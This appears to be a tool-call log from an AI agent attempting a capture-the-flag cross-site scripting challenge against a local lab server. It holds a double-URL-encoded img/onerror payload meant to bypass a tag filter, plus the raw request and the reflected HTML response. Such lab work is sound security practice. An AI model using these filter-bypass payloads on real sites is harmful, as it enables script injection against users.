# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-4
- **Identifier**: double_encoded_angle_bypass
- **Call ID**: 3KYTs8x0k0V9srYIvxqO11yJrzJ

## Parameters

Parameter generation took **31.12s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "double_encoded_angle_bypass",
  "params": {
    "url": "http://127.0.0.1:32801/page",
    "query-params": "name=%253Cimg%2520src%253Dx%2520onerror%253Dalert%2528%27XSS%27%29%253E",
    "keyword": "img",
    "timeout": 10,
    "redirect-times": 0,
    "show-request": "yes"
  },
  "call_expectations": "~3s, success when response shows unencoded <img> tag (double decode bypass) or differs from 'Sorry you cant use that tag'; if same Sorry message then filter works on pre-decode level; if TypeError then input passed filter and entered eval path"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: img
method: GET
query-params: name=%253Cimg%2520src%253Dx%2520onerror%253Dalert%2528%27XSS%27%29%253E
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32801/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32801/page)
[info] request packet (266 bytes):
GET /page?name=%25253Cimg%252520src%25253Dx%252520onerror%25253Dalert%252528%2527XSS%2527%2529%25253E HTTP/1.1
Host: 127.0.0.1:32801
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32801 is open
[info] dns: 86ns, connect: 145.384µs, server: 2.189879873s, total: 2.19074391s
[info] response: HTTP/1.0 200 OK (body size: 1060)
[info] request packet [size:266] saved to /home/djx/yakit-projects/temp/http-request-3659761430.txt
[info] response packet [size:1237] saved to /home/djx/yakit-projects/temp/http-response-279641593.txt
[info] response packet (1237 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 08 Dec 2026 15:49:02 GMT
Content-Length: 1060


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > %253Cimg%2520src%253Dx%2520onerror%253Dalert%2528%27XSS%27%29%253E>
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: img
[info] keyword match:
  18 |         <div class="widget__content">
  19 |             <div class="box">
  20 |                 <form class="box-form">
  21 >                     <img class="text-img" src="static/img/logo5_white.png">
                             ^~~~                                                 
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 |                     <input type=text name=name placeholder="Enter your name..." > %253Cimg%2520src%253Dx%2520onerror%253Dalert%2528%27XSS%27%29%253E>

[info] keyword match:
  18 |         <div class="widget__content">
  19 |             <div class="box">
  20 |                 <form class="box-form">
  21 >                     <img class="text-img" src="static/img/logo5_white.png">
                                             ^~~~                                 
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 |                     <input type=text name=name placeholder="Enter your name..." > %253Cimg%2520src%253Dx%2520onerror%253Dalert%2528%27XSS%27%29%253E>

[info] keyword match:
  18 |         <div class="widget__content">
  19 |             <div class="box">
  20 |                 <form class="box-form">
  21 >                     <img class="text-img" src="static/img/logo5_white.png">
                                                              ^~~~                
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 |                     <input type=text name=name placeholder="Enter your name..." > %253Cimg%2520src%253Dx%2520onerror%253Dalert%2528%27XSS%27%29%253E>

[info] keyword match:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                        ^~~~                                                                                                                                                                                                               
  24 |                     <input type=text name=name placeholder="Enter your name..." > %253Cimg%2520src%253Dx%2520onerror%253Dalert%2528%27XSS%27%29%253E>
  25 |                 </form>
  26 |             </div>

[info] keyword match:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                        ^~~~                                                                                                                                                                                               
  24 |                     <input type=text name=name placeholder="Enter your name..." > %253Cimg%2520src%253Dx%2520onerror%253Dalert%2528%27XSS%27%29%253E>
  25 |                 </form>
  26 |             </div>

[info] keyword match:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > %253Cimg%2520src%253Dx%2520onerror%253Dalert%2528%27XSS%27%29%253E>
                                                                                               ^~~~                                                         
  25 |                 </form>
  26 |             </div>
  27 |         </div>

``````````

## STDERR

(empty)
